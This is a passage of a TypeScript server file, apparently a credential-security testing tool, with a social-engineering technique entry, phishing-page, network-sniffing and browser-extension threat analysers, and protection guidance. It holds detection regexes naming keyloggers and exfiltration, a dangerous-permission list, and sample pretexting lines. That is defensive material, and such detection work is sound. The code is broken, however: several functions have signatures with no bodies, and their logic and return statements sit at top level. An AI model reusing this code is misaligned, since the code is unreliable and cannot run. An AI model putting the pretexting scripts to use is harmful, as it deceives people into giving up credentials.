      "Retail POS system breaches"
    ],
    legalStatus: "FELONY in virtually all jurisdictions - Serious criminal charges"
  },
  {
    id: "social-engineering",
    name: "Social Engineering / Pretexting",
    category: "social",
    difficulty: "advanced",
    description: "Manipulates people into voluntarily revealing credentials through psychological manipulation",
    technicalDetails: `
SOCIAL ENGINEERING ATTACK VECTORS:
====================================

1. Pretexting:
   └── Creating a fabricated scenario (pretext)
   └── Examples: IT support calling about "account issue"
   └── "Your boss needs this password urgently"
   └── "We're doing a security audit, please provide..."

2. Phishing Variants:
   └── Spear phishing (targeted individual)
   └── Whaling (targeting executives/C-suite)
   └── Vishing (voice phishing - phone calls)
   └── Smishing (SMS phishing)
   └── Business Email Compromise (BEC)

3. Baiting:
   └── Leaving infected USB drives ("curiosity bait")
   └── "Confidential" documents with malware
   └── Free software/games with credential stealers

4. Quid Pro Quo:
   └── Offering something in exchange for credentials
   └── "I'll fix your computer if you give me..."
   └── Free gift card for completing "survey"

5. Tailgating/Piggybacking:
   └── Following authorized person into secure area
   └── "Hold the door please"
   └── Physical access leads to credential theft opportunity

Psychological Principles Exploited:
├── Authority: People obey authority figures
├── Urgency: Time pressure reduces critical thinking
├── Trust: Exploiting existing relationships/brands
├── Reciprocity: Giving something creates obligation
├── Social Proof: "Everyone else is doing it"
└── Scarcity: Limited time offers create FOMO
`,
    detectionMethods: [
      "Security awareness training for employees",
      "Verification procedures for sensitive requests",
      "Multi-factor authentication (mitigates stolen creds)",
      "Out-of-band verification for password changes",
      "Reporting mechanisms for suspicious contacts"
    ],
    preventionMechanisms: [
      "Never share passwords via phone/email/chat",
      "Verify identity through separate channel",
      "Establish clear policies for credential handling",
      "Regular security awareness training",
      "Incident reporting culture (no blame for reporting)"
    ],
    realWorldExamples: [
      "RSA SecurID breach (2011) - spear phishing email",
      "Target Corp breach (2013) - HVAC vendor credentials",
      "Sony Pictures (2014) - executive spear phishing",
      "Many BEC scams costing millions annually"
    ],
    legalStatus: "FRAUD - Criminal offense; civil liability also applies"
  }
];

/**
 * Analyze phishing page structure for indicators
 */
function analyzePhishingPage(pageContent: {
  url?: string;
  html?: string;
  formAction?: string;
  hasPasswordInput?: boolean;
  externalScripts?: string[];
  redirectsTo?: string;
}): {
  isSuspicious: boolean;
  riskScore: number; // 0-100
  indicators: PhishingIndicator[];
  verdict: string;
}

interface PhishingIndicator {
  type: "url_anomaly" | "form_action" | "javascript_obfuscation" | "ssl_issue" | "content_mismatch" | "redirect_pattern";
  severity: "critical" | "high" | "medium" | "low";
  description: string;
  evidence?: string;
}

// Initialize indicators array inside function
const localIndicators: PhishingIndicator[] = [];

// Check URL characteristics
if (pageContent.url) {
  try {
    const url = new URL(pageContent.url);
    
    // Check for IP address instead of domain
    if (/^\d+\.\d+\.\d+\.\d+$/.test(url.hostname)) {
      localIndicators.push({
        type: "url_anomaly",
        severity: "critical",
        description: "URL uses IP address instead of domain name",
        evidence: url.hostname
      });
    }
    
    // Check for lookalike characters/homoglyphs
    const suspiciousChars = ['а', 'е', 'о', 'р', 'с', 'у', 'х']; // Cyrillic lookalikes
    if (suspiciousChars.some(c => url.hostname.includes(c))) {
      localIndicators.push({
        type: "url_anomaly",
        severity: "critical",
        description: "URL contains homoglyph/lookalike characters (possible IDN spoofing)",
        evidence: url.hostname
      });
    }
    
    // Check for suspicious TLDs
    const suspiciousTLDs = ['.tk', '.ml', '.ga', '.cf', '.gq', '.xyz'];
    if (suspiciousTLDs.some(tld => url.hostname.endsWith(tld))) {
      localIndicators.push({
        type: "url_anomaly",
        severity: "medium",
        description: `URL uses suspicious TLD commonly associated with malicious sites`,
        evidence: url.hostname
      });
    }
    
    // Check for excessive subdomain levels
    const dotCount = url.hostname.split('.').length - 1;
    if (dotCount > 4) {
      localIndicators.push({
        type: "url_anomaly",
        severity: "low",
        description: "Unusual number of subdomain levels",
        evidence: `${dotCount} levels`
      });
    }
  } catch {
    // Invalid URL
  }
}

// Check form action
if (pageContent.formAction) {
  try {
    const actionUrl = new URL(pageContent.formAction, pageContent.url);
    
    // External form action (different domain)
    if (pageContent.url) {
      const pageUrl = new URL(pageContent.url);
      if (actionUrl.hostname !== pageUrl.hostname) {
        localIndicators.push({
          type: "form_action",
          severity: "high",
          description: "Form submits to different domain than page URL",
          evidence: `Form: ${actionUrl.hostname} vs Page: ${pageUrl.hostname}`
        });
      }
    }
    
    // Non-HTTPS form action
    if (actionUrl.protocol !== 'https:') {
      localIndicators.push({
        type: "form_action",
        severity: "high",
        description: "Form submits over insecure connection (HTTP)",
        evidence: actionUrl.protocol
      });
    }
    
    // Data: URI or javascript: protocol
    if (actionUrl.protocol === 'data:' || actionUrl.protocol === 'javascript:') {
      localIndicators.push({
        type: "form_action",
        severity: "critical",
        description: "Form uses dangerous protocol for submission",
        evidence: actionUrl.protocol
      });
    }
  } catch {
    localIndicators.push({
      type: "form_action",
      severity: "high",
      description: "Invalid form action URL"
    });
  }
}

// Check for password input presence
if (pageContent.hasPasswordInput === false) {
  // Login page without password field is suspicious
  localIndicators.push({
    type: "content_mismatch",
    severity: "medium",
    description: "Expected password input not found in page"
  });
}

// Check external scripts
if (pageContent.externalScripts && pageContent.externalScripts.length > 0) {
  const suspiciousScriptPatterns = [
    /keylogger/i,
    /steal/i,
    /capture/i,
    /exfil/i,
    /credential/i
  ];
  
  pageContent.externalScripts.forEach(script => {
    if (suspiciousScriptPatterns.some(pattern => pattern.test(script))) {
      localIndicators.push({
        type: "javascript_obfuscation",
        severity: "high",
        description: "External script matches suspicious pattern",
        evidence: script
      });
    }
  });
  
  // Too many external scripts
  if (pageContent.externalScripts.length > 10) {
    localIndicators.push({
      type: "javascript_obfuscation",
      severity: "low",
      description: "Unusually high number of external scripts",
      evidence: `${pageContent.externalScripts.length} scripts`
    });
  }
}

// Calculate risk score
let riskScore = 0;
localIndicators.forEach(ind => {
  switch (ind.severity) {
    case "critical": riskScore += 30; break;
    case "high": riskScore += 20; break;
    case "medium": riskScore += 10; break;
    case "low": riskScore += 5; break;
  }
});
riskScore = Math.min(100, riskScore);

return {
  isSuspicious: riskScore > 30,
  riskScore,
  indicators: localIndicators,
  verdict: riskScore > 70 ? "HIGH LIKELIHOOD OF PHISHING" 
    : riskScore > 40 ? "SUSPICIOUS - INVESTIGATE FURTHER"
    : riskScore > 20 ? "LOW RISK BUT SOME INDICATORS"
    : "APPEARS LEGITIMATE"
};
}

/**
 * Network sniffing indicator analysis
 */
function analyzeSniffingIndicators(networkContext: {
  networkType: "public_wifi" | "corporate" | "home" | "unknown";
  encryptionEnabled: boolean;
  protocolUsage: string[];
  arpTable?: Array<{ip: string; mac: string}>;
  gatewayMAC?: string;
}): {
  sniffingRisk: "critical" | "high" | "medium" | "low";
  vulnerableProtocols: string[];
  recommendations: string[];
  indicators: string[];
}

const indicators: string[] = [];
const vulnerableProtocols: string[] = [];
let sniffingRisk: "critical" | "high" | "medium" | "low" = "low";

// Check for cleartext protocols
const cleartextProtocols = {
  "HTTP": "Credentials transmitted in cleartext",
  "FTP": "Login credentials in cleartext",
  "TELNET": "All data including credentials in cleartext",
  "POP3": "Email credentials in cleartext",
  "IMAP": "Email credentials in cleartext",
  "SMTP-AUTH": "Authentication in cleartext",
  "NNTP": "Credentials potentially exposed"
};

networkContext.protocolUsage.forEach(proto => {
  const upperProto = proto.toUpperCase();
  if (cleartextProtocols[upperProto]) {
    vulnerableProtocols.push(upperProto);
    indicators.push(`${upperProto}: ${cleartextProtocols[upperProto]}`);
  }
});

// Network type assessment
switch (networkContext.networkType) {
  case "public_wifi":
    sniffingRisk = "critical";
    indicators.push("Public WiFi networks are high-risk for sniffing");
    indicators.push("Any device on the network could be capturing traffic");
    break;
  case "corporate":
    if (!networkContext.encryptionEnabled) {
      sniffingRisk = "high";
      indicators.push("Corporate network without encryption");
    } else {
      sniffingRisk = "medium";
      indicators.push("Corporate network - internal threat possible");
    }
    break;
  case "home":
    sniffingRisk = vulnerableProtocols.length > 0 ? "medium" : "low";
    break;
}

// Check ARP table for anomalies (simplified)
if (networkContext.arpTable && networkContext.gatewayMAC) {
  const gatewayEntries = networkContext.arpTable.filter(
    entry => entry.mac === networkContext.gatewayMAC
  );
  
  if (gatewayEntries.length === 0) {
    indicators.push("Gateway MAC not found in ARP table - possible ARP spoofing");
    sniffingRisk = sniffingRisk === "low" ? "medium" : sniffingRisk;
  } else if (gatewayEntries.length > 1) {
    indicators.push("Multiple IPs claiming same MAC as gateway - ARP anomaly detected");
    sniffingRisk = "high";
  }
}

// Upgrade risk if vulnerable protocols present
if (vulnerableProtocols.length >= 3) {
  sniffingRisk = "critical";
} else if (vulnerableProtocols.length >= 1) {
  sniffingRisk = sniffingRisk === "low" ? "medium" : sniffingRisk;
}

const recommendations: string[] = [];
if (vulnerableProtocols.length > 0) {
  recommendations.push(`Disable/migrate these protocols: ${vulnerableProtocols.join(", ")}`);
}
recommendations.push("Enable TLS 1.3 for all communications");
recommendations.push("Use VPN on any untrusted network");
if (networkContext.networkType === "public_wifi") {
  recommendations.push("Avoid accessing sensitive accounts on public WiFi");
  recommendations.push("Use mobile data hotspot as alternative");
}

return {
  sniffingRisk,
  vulnerableProtocols,
  recommendations,
  indicators
};

/**
 * Browser extension threat analysis
 */
function analyzeExtensionThreat(extensionInfo: {
  name: string;
  permissions: string[];
  hasBackgroundScript: boolean;
  accessesCookies: boolean;
  accessesAllUrls: boolean;
  hasWebRequest: boolean;
  publisher?: string;
  rating?: number;
  reviewCount?: number;
}): {
  threatLevel: "malicious" | "suspicious" | "caution" | "safe";
  riskFactors: ExtensionRiskFactor[];
  recommendations: string[];
}

interface ExtensionRiskFactor {
  permission: string;
  risk: "critical" | "high" | "medium" | "low";
  reason: string;
}

const riskFactors: ExtensionRiskFactor[] = [];

// Permission-based risk assessment
const dangerousPermissions: Record<string, { risk: "critical" | "high" | "medium" | "low"; reason: string }> = {
  "<all_urls>": { risk: "critical", reason: "Can read/modify ALL website content including credentials" },
  "cookies": { risk: "critical", reason: "Can steal session cookies for account takeover" },
  "webRequest": { risk: "high", reason: "Can intercept and modify all network requests" },
  "webRequestBlocking": { risk: "high", reason: "Can block/modify requests, potential MITM" },
  "webNavigation": { risk: "medium", reason: "Can track browsing history and habits" },
  "tabs": { risk: "medium", reason: "Can read tab URLs including those with sensitive data" },
  "history": { risk: "medium", reason: "Can read entire browsing history" },
  "keyboard": { risk: "critical", reason: "Keylogging capability - captures all typed text" },
  "clipboardRead": { risk: "high", reason: "Can read clipboard (password managers copy to clipboard)" },
  "clipboardWrite": { risk: "medium", reason: "Can modify clipboard for injection attacks" },
  "debugger": { risk: "high", reason: "Can debug pages, access all variables and DOM" },
  "nativeMessaging": { risk: "medium", reason: "Can communicate with native apps (potential escape)" }
};

extensionInfo.permissions.forEach(perm => {
  const permUpper = perm.toUpperCase();
  const dangerInfo = dangerousPermissions[perm] || dangerousPermissions[permUpper];
  
  if (dangerInfo) {
    riskFactors.push({
      permission: perm,
      risk: dangerInfo.risk,
      reason: dangerInfo.reason
    });
  }
});

// Behavioral indicators
if (extensionInfo.accessesAllUrls && extensionInfo.accessesCookies) {
  riskFactors.push({
    permission: "Combination: <all_urls> + cookies",
    risk: "critical",
    reason: "This combination allows complete credential theft from any website"
  });
}

if (extensionInfo.hasWebRequest && extensionInfo.hasBackgroundScript) {
  riskFactors.push({
    permission: "Combination: webRequest + background script",
    risk: "high",
    reason: "Can silently intercept and exfiltrate data"
  });
}

// Publisher trust assessment
if (extensionInfo.publisher) {
  const knownPublishers = ["google", "mozilla", "microsoft", "mozilla foundation"];
  const isTrusted = knownPublishers.some(p => 
    extensionInfo.publisher!.toLowerCase().includes(p)
  );
  
  if (!isTrusted && riskFactors.filter(r => r.risk === "critical").length > 0) {
    riskFactors.push({
      permission: "Publisher Trust",
      risk: "high",
      reason: `Unknown publisher "${extensionInfo.publisher}" with dangerous permissions`
    });
  }
}

// Rating assessment
if (extensionInfo.rating !== undefined && extensionInfo.rating < 3 && extensionInfo.reviewCount > 100) {
  riskFactors.push({
    permission: "User Reviews",
    risk: "medium",
    reason: `Low rating (${extensionInfo.rating}/5) with significant review count suggests issues`
  });
}

// Determine overall threat level
const criticalCount = riskFactors.filter(r => r.risk === "critical").length;
const highCount = riskFactors.filter(r => r.risk === "high").length;

let threatLevel: "malicious" | "suspicious" | "caution" | "safe";
if (criticalCount >= 2 || (criticalCount >= 1 && highCount >= 2)) {
  threatLevel = "malicious";
} else if (criticalCount >= 1 || highCount >= 3) {
  threatLevel = "suspicious";
} else if (highCount >= 1 || riskFactors.length >= 3) {
  threatLevel = "caution";
} else {
  threatLevel = "safe";
}

const recommendations: string[] = [];
if (threatLevel !== "safe") {
  recommendations.push("Remove this extension immediately if threat level is 'malicious' or 'suspicious'");
  recommendations.push("Review the exact permissions requested vs. functionality needed");
  recommendations.push("Check extension source code if available (Chrome Web Store Source)");
  recommendations.push("Consider alternatives with fewer permissions");
}
if (threatLevel === "safe" && riskFactors.length > 0) {
  recommendations.push("Extension appears safe but monitor for permission updates");
}

return {
  threatLevel,
  riskFactors,
  recommendations
};

// NEW API ENDPOINTS FOR CREDENTIAL HARVESTING ANALYSIS

app.get('/api/harvesting/techniques', (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  return c.json({
    success: true,
    techniques: harvestingTechniques,
    categories: [...new Set(harvestingTechniques.map(t => t.category))]
  });
});

app.get('/api/harvesting/techniques/:category', (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  const category = c.req.param('category');
  const filtered = harvestingTechniques.filter(t => t.category === category);
  
  if (filtered.length === 0) {
    return c.json({ 
      error: 'Category not found', 
      availableCategories: [...new Set(harvestingTechniques.map(t => t.category))] 
    }, { status: 404 });
  }
  
  return c.json({ success: true, techniques: filtered });
});

app.post('/api/analyze/phishing-page', async (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  try {
    const body = await c.req.json() as {
      url?: string;
      html?: string;
      formAction?: string;
      hasPasswordInput?: boolean;
      externalScripts?: string[];
      redirectsTo?: string;
    };
    
    const result = analyzePhishingPage(body);
    
    logger.audit('Phishing page analyzed', {
      action: 'ANALYZE_PHISHING_PAGE',
      resource: 'phishing-analysis',
      ip: c.req.header('X-Forwarded-'),
      success: true,
      details: { 
        url: body.url, 
        isSuspicious: result.isSuspicious,
        riskScore: result.riskScore
      }
    });
    
    return c.json({ success: true, analysis: result });
  } catch (error: any) {
    logger.error('Phishing analysis failed', error);
    return c.json({ error: error.message }, 500);
  }
});

app.post('/api/analyze/sniffing-risk', async (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  try {
    const body = await c.req.json() as {
      networkType: "public_wifi" | "corporate" | "home" | "unknown";
      encryptionEnabled: boolean;
      protocolUsage: string[];
      arpTable?: Array<{ip: string; mac: string}>;
      gatewayMAC?: string;
    };
    
    const result = analyzeSniffingIndicators(body);
    
    return c.json({ success: true, analysis: result });
  } catch (error: any) {
    logger.error('Sniffing risk analysis failed', error);
    return c.json({ error: error.message }, 500);
  }
});

app.post('/api/analyze/extension-threat', async (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  try {
    const body = await c.req.json() as {
      name: string;
      permissions: string[];
      hasBackgroundScript: boolean;
      accessesCookies: boolean;
      accessesAllUrls: boolean;
      hasWebRequest: boolean;
      publisher?: string;
      rating?: number;
      reviewCount?: number;
    };
    
    const result = analyzeExtensionThreat(body);
    
    return c.json({ success: true, analysis: result });
  } catch (error: any) {
    logger.error('Extension threat analysis failed', error);
    return c.json({ error: error.message }, 500);
  }
});

app.get('/api/protection/mechanisms', (c) => {
  if (!checkAuth(c)) {
    return c.json({ error: 'Authentication required' }, 401);
  }
  
  return c.json({
    success: true,
    protectionMechanisms: {
      userEducation: {
        title: "User Security Awareness Training",
        effectiveness: "Medium",
        implementation: [
          "Regular phishing simulation exercises",
          "Security awareness newsletters",
          "Interactive training modules",
          "Incident reporting procedures"
        ]
      },
      technicalControls: {
        title: "Technical Prevention Measures",
        effectiveness: "High",
        implementation: [
          "Multi-Factor Authentication (MFA/TOTP/FIDO2)",
          "Email authentication (SPF/DKIM/DMARC)",
          "Web filtering and URL categorization",
          "Endpoint detection and response (EDR)",
          "DNS filtering (Quad9, OpenDNS)"
        ]
      },
      networkSecurity: {
        title: "Network-Level Protections",
        effectiveness: "High",
        implementation: [
          "TLS 1.3 enforcement for all web traffic",
          "HSTS preloading",
          "Certificate pinning for critical sites",
          "Network segmentation and microsegmentation",
          "802.1X for network access control"
        ]
      },
      monitoring: {
        title: "Detection and Monitoring",
        effectiveness: "High",
        implementation: [
          "SIEM integration for credential abuse detection",
          "UEBA (User Behavior Analytics)",
          "Impossible travel detection",
          "Credential stuffing rate limiting",
          "Dark web monitoring for breached credentials"
        ]
      },
      passwordPolicies: {
        title: "Password Security Policies",
        effectiveness: "Medium-High",
        implementation: [
          "Minimum 12+ character length requirement",
          "Banned password lists (haveibeenpwned integration)",
          "Password manager mandate/enforcement",
          "Regular forced rotation (controversial but common)",
          "Passphrase support for better usability"
        ]
      }
    }
  });
});

// ============================================================================
// START SERVER
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🔐 SECURITI CREDENTIAL HARVESTER (REAL)                    ║
║   ─────────────────────────────                               ║
║   Password & Credential Security Testing                       ║
║                                                               ║
║   ⚠️  For AUTHORIZED security testing only!            ⚠️   ║
║                                                               ║
║   Features:                                                   ║
║   • Real Entropy Calculation                                   ║
║   • Have I Been Pwned Integration                             ║
║   • K-Anonymity Privacy Preserving                            ║
║   • Hash Cracking Speed Estimates                             ║
║   • Pattern Detection                                          ║
║   • Crack Time Estimation                                    ║
║   • Credential Stuffing Risk Assessment                      ║
║   • Credential Harvesting Technique Analysis (NEW)           ║
║   • Phishing Page Structure Detection (NEW)                   ║
║   • Network Sniffing Risk Analysis (NEW)                      ║
║   • Browser Extension Threat Analysis (NEW)                  ║
║   • Protection Mechanisms Reference (NEW)                    ║
║   • Authentication Required                                   ║
║   • Full Audit Logging                                        ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

logger.info('Credential Harvester started', { port: PORT, mode: 'REAL' });

export default {
  port: PORT,
  fetch: app.fetch
};
